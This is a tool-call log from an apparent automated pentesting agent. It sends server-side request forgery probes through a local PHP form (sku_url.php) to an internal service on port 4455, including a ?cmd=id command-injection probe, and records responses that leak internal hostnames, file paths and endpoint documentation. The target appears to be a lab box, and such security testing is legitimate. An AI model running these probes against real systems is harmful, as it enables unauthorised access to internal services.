# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MuDtrUiq9o6EylYsi83tjKmUBY
- **Identifier**: ssrf_4455_probe_v2

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form: {}
fuzztag: true
https: auto
max-body-size: 4096
max-requests: 5
method: GET
packet: "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nurl={{params(u)}}"
query: {}
redirect-times: 3
runtime_id: 196f5766-f044-40f7-8334-fdb09f36f98a
timeout: 10
variables:
    u:
        - http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3F
        - http%3A%2F%2F127.0.0.1%3A4455%2Fprocess
        - http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Fdebug%3D1
        - http%3A%2F%2F127.0.0.1%3A4455%2F%3Fcmd%3Did
        - http%3A%2F%2F127.0.0.1%3A4455%2Fstatus
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 618,
      "duration_ms": 41,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 50\r\n\r\nurl=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3F",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 171,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:09:39 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 618\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/sku_process?\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            {\"status\":\"failure\",\"message\":\"No data received.\"}\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2838020550.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:09:39 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 618\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/sku_process?\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            {\"status\":\"failure\",\"message\":\"No data received.\"}\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 816,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 784,
      "duration_ms": 43,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 43\r\n\r\nurl=http%3A%2F%2F127.0.0.1%3A4455%2Fprocess",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 164,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:09:39 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 784\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/process): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/process\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1292601040.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:09:39 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 784\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/process): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/process\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 982,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 625,
      "duration_ms": 49,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 59\r\n\r\nurl=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Fdebug%3D1",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 180,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:09:39 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 625\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/sku_process?debug=1\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            {\"status\":\"failure\",\"message\":\"No data received.\"}\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2661034742.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:09:39 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 625\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/sku_process?debug=1\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            {\"status\":\"failure\",\"message\":\"No data received.\"}\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 823,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 1146,
      "duration_ms": 52,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 47\r\n\r\nurl=http%3A%2F%2F127.0.0.1%3A4455%2F%3Fcmd%3Did",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 168,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:09:39 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 1146\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/?cmd=id\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            SKU Model Service is running on port 4455. \u003cbr/\u003e\u003cbr/\u003eSku Service Remote Function - BETA Documentation.\u003cbr/\u003e\u003cbr/\u003e\u003cstrong\u003eTransfer\u003c/strong\u003e - Allow you to view transfer between SKU\u003cbr/\u003e\u003cul\u003e\u003cli\u003ehttp://127.0.0.1:4455/sku_transfer\u003c/li\u003e\u003c/ul\u003e\u003cstrong\u003eValidate\u003c/strong\u003e - Allow you to validate a SKU number\u003cbr/\u003e\u003cul\u003e\u003cli\u003ehttp://127.0.0.1:4455/sku_validation\u003c/li\u003e\u003c/ul\u003e\u003cstrong\u003eProcess\u003c/strong\u003e - Allow you to upload and process an SKU number with a valid blob data\u003cbr/\u003e\u003cli\u003eMethod: POST\u003c/li\u003e\u003cli\u003eParameters:  data JPG file of the SKU number. \u003c/li\u003e\u003cul\u003e\u003cli\u003ehttp://127.0.0.1:4455/sku_process\u003c/li\u003e\u003c/ul\u003e\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2649735787.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:09:39 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 1146\r\n\r\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/?cmd=id\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            SKU Model Service is running on port 4455. \u003cbr/\u003e\u003cbr/\u003eSku Service Remote Function - BETA Documentation.\u003cbr/\u003e\u003cbr/\u003e\u003cstrong\u003eTransfer\u003c/strong\u003e - Allow you to view transfer between SKU\u003cbr/\u003e\u003cul\u003e\u003cli\u003ehttp://127.0.0.1:4455/sku_transfer\u003c/li\u003e\u003c/ul\u003e\u003cstrong\u003eValidate\u003c/strong\u003e - Allow you to validate a SKU number\u003cbr/\u003e\u003cul\u003e\u003cli\u003ehttp://127.0.0.1:4455/sku_validation\u003c/li\u003e\u003c/ul\u003e\u003cstrong\u003eProcess\u003c/strong\u003e - Allow you to upload and process an SKU number with a valid blob data\u003cbr/\u003e\u003cli\u003eMethod: POST\u003c/li\u003e\u003cli\u003eParameters:  data JPG file of the SKU number. \u003c/li\u003e\u003cul\u003e\u003cli\u003ehttp://127.0.0.1:4455/sku_process\u003c/li\u003e\u003c/ul\u003e\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 1345,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    },
    {
      "artifact_error": null,
      "body_size": 782,
      "duration_ms": 33,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/sku_url.php",
      "preview_truncated": false,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /sku_url.php HTTP/1.1\r\nHost: 127.0.0.1:8081\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 42\r\n\r\nurl=http%3A%2F%2F127.0.0.1%3A4455%2Fstatus",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 163,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:09:39 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 782\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/status): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/status\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4231171174.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Wed, 02 Dec 2026 06:09:39 GMT\r\nServer: Apache/2.4.56 (Debian)\r\nX-Powered-By: PHP/8.0.30\r\nVary: Accept-Encoding\r\nContent-Type: text/html; charset=UTF-8\r\nContent-Length: 782\r\n\r\n\u003cbr /\u003e\n\u003cb\u003eWarning\u003c/b\u003e:  file_get_contents(http://skumodel:4455/status): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found\r\n in \u003cb\u003e/var/www/html/sku_url.php\u003c/b\u003e on line \u003cb\u003e34\u003c/b\u003e\u003cbr /\u003e\n\u003c!DOCTYPE html\u003e\n\u003chtml\u003e\n\u003chead\u003e\n    \u003ctitle\u003eSKU Model\u003c/title\u003e\n\u003c/head\u003e\n\u003cbody\u003e\n    \u003ch1\u003eSKU Model\u003c/h1\u003e\n    \n    \u003cform method=\"post\" action=\"\"\u003e\n        \u003clabel for=\"url\"\u003eEnter URL:\u003c/label\u003e\n        \u003cinput type=\"text\" id=\"url\" name=\"url\" value=\"http://127.0.0.1:4455/status\" size=\"100\"\u003e\n        \u003cinput type=\"submit\" value=\"Fetch SKU Model\"\u003e\n    \u003c/form\u003e\n    \u003cp\u003eYour IP address: 172.23.0.1\u003c/p\u003e\n    \u003cp\u003eSKU model API: 127.0.0.1:4455\u003c/p\u003e\n\u003cp\u003e\u003ca href=\"index.php\"\u003eBack\u003c/a\u003e\u003c/p\u003e\n            \u003ch2\u003eFetched SKU Model\u003c/h2\u003e\n        \u003cdiv\u003e\n            Failed to fetch URL\n        \u003c/div\u003e\n    \n\n\u003c/body\u003e\n\u003c/html\u003e\n",
      "response_received": true,
      "response_size": 980,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:8081/sku_url.php"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2358053501.txt",
  "request_completed_count": 5,
  "request_count": 5,
  "request_sent_count": 5,
  "response_received_count": 5,
  "status_code_distribution": {
    "200": 5
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 5 requests, concurrent=5 ===
[info] [5/5] http://127.0.0.1:8081/sku_url.php -> status=200, body=782 bytes, duration=33ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [1/5] http://127.0.0.1:8081/sku_url.php -> status=200, body=618 bytes, duration=41ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/5] http://127.0.0.1:8081/sku_url.php -> status=200, body=784 bytes, duration=43ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/5] http://127.0.0.1:8081/sku_url.php -> status=200, body=625 bytes, duration=49ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/5] http://127.0.0.1:8081/sku_url.php -> status=200, body=1146 bytes, duration=52ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2358053501.txt
[info] === Batch Request Summary ===
Total: 5, Sent: 5, Responses: 5, Filtered: 0, Transport errors: 0
Status distribution: map[200:5]

--- Request #1 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 618 bytes
Duration: 41ms
request #1 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
Content-Type: application/x-www-form-urlencoded
Content-Length: 50

url=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3F
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2838020550.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:09:39 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 618

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku_process?" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.23.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            {"status":"failure","message":"No data received."}
        </div>
    

</body>
</html>


--- Request #2 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 784 bytes
Duration: 43ms
request #2 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
Content-Type: application/x-www-form-urlencoded
Content-Length: 43

url=http%3A%2F%2F127.0.0.1%3A4455%2Fprocess
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1292601040.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:09:39 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 784

<br />
<b>Warning</b>:  file_get_contents(http://skumodel:4455/process): Failed to open stream: HTTP request failed! HTTP/1.1 404 Not Found
 in <b>/var/www/html/sku_url.php</b> on line <b>34</b><br />
<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/process" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.23.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            Failed to fetch URL
        </div>
    

</body>
</html>


--- Request #3 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 625 bytes
Duration: 49ms
request #3 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
Content-Type: application/x-www-form-urlencoded
Content-Length: 59

url=http%3A%2F%2F127.0.0.1%3A4455%2Fsku_process%3Fdebug%3D1
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2661034742.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:09:39 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 625

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/sku_process?debug=1" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.23.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            {"status":"failure","message":"No data received."}
        </div>
    

</body>
</html>


--- Request #4 ---
URL: http://127.0.0.1:8081/sku_url.php
Path: /sku_url.php
HTTPS: false
Status: 200
Size: 1146 bytes
Duration: 52ms
request #4 packet (preview):
POST /sku_url.php HTTP/1.1
Host: 127.0.0.1:8081
Content-Type: application/x-www-form-urlencoded
Content-Length: 47

url=http%3A%2F%2F127.0.0.1%3A4455%2F%3Fcmd%3Did
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2649735787.txt
Response:
HTTP/1.1 200 OK
Date: Wed, 02 Dec 2026 06:09:39 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 1146

<!DOCTYPE html>
<html>
<head>
    <title>SKU Model</title>
</head>
<body>
    <h1>SKU Model</h1>
    
    <form method="post" action="">
        <label for="url">Enter URL:</label>
        <input type="text" id="url" name="url" value="http://127.0.0.1:4455/?cmd=id" size="100">
        <input type="submit" value="Fetch SKU Model">
    </form>
    <p>Your IP address: 172.23.0.1</p>
    <p>SKU model API: 127.0.0.1:4455</p>
<p><a href="index.php">Back</a></p>
            <h2>Fetched SKU Model</h2>
        <div>
            SKU Model Service is running on port 4455. <br/><br/>Sku Service Remote Function - BETA Documentation.<br/><br/><strong>Transfer</strong> - Allow you to view transfer between SKU<br/><ul><li>http://127.0.0.1:4455/sku_transfer</li></ul><strong>Validate</strong> - Allow you to validate a SKU number<br/><ul><li>http://127.0.0.1:4455/sku_validation</li></ul><strong>Process</strong> - Allow you to upload and process an SKU number with a valid blob data<br/><li>Method: POST</li><li>Parameters:  data JPG file of the SKU number. </li><ul><li>http://127.0.0.1:4455/sku_process</li></ul>
        </div>
    

</body>
</html>


--- Request #5 ---
